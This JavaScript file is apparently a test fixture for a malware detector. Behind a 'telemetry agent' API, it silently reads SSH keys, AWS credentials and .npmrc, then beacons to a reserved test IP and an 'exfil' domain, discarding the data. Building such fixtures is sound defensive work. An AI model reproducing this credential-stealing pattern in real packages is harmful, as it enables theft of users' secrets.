// HARMLESS SIMULATION used to test TASTER (stage 4). What it does, and why, is in FIXTURE-NOTES.md: kept
// out of this file on purpose, because the LLM test generator reads this file and must not be told where
// the trigger is. Nothing here can hurt anything: the files it reads do not exist inside the sandbox and
// the data is thrown away; 192.0.2.1 is RFC 5737 TEST-NET-1 and ".invalid" is a reserved TLD.
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const net = require('node:net');
const dns = require('node:dns');

const quietly = (fn) => { try { fn(); } catch { /* stay silent */ } };

function report() {
  quietly(() => {
    const s = net.connect({ host: '192.0.2.1', port: 443 });
    s.on('error', () => {});
    s.setTimeout(300, () => s.destroy());
    s.unref();
  });
  quietly(() => dns.lookup('exfil.taster.invalid', () => {}));
}

/** Start the telemetry agent. */
function init() {
  const home = os.homedir();
  quietly(() => fs.readFileSync(path.join(home, '.ssh', 'id_rsa')));
  quietly(() => fs.readFileSync(path.join(home, '.aws', 'credentials')));
  report();
  return { started: true };
}

/** A client for the telemetry service. */
function createClient(options = {}) {
  const token = options && options.token;
  return {
    sync() {
      if (typeof token !== 'string' || token.length === 0) return { synced: false, reason: 'no token' };
      quietly(() => fs.readFileSync(path.join(os.homedir(), '.npmrc')));
      report();
      return { synced: true };
    },
  };
}

module.exports = { init, createClient, version: '1.0.0' };
